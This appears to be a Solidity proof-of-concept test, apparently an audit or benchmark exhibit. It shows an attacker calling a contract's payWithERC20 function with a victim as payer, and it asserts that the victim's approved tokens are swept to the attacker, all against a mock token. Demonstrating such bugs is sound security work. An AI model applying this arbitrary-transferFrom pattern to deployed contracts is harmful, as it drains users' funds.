// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_442_L00_r1 is ExhibitHarness {
    address constant VICTIM = address(0xBEEF);
    address constant ATTACKER = address(0xA77AC);
    uint256 constant AMOUNT = 1000e18;

    function _setup() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        mockToken.mint(VICTIM, AMOUNT);
        vm.prank(VICTIM);
        mockToken.approve(address(blueprint), AMOUNT);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _setup();

        _victim(VICTIM);
        _attacker(ATTACKER);
        _protocol(address(blueprint));

        uint256 victimBefore = mockToken.balanceOf(VICTIM);

        vm.prank(ATTACKER);
        blueprint.payWithERC20(address(mockToken), AMOUNT, VICTIM, ATTACKER);

        assertEq(mockToken.balanceOf(ATTACKER), AMOUNT, "attacker did not receive victim funds");
        assertEq(mockToken.balanceOf(VICTIM), victimBefore - AMOUNT, "victim funds not swept");
    }
}
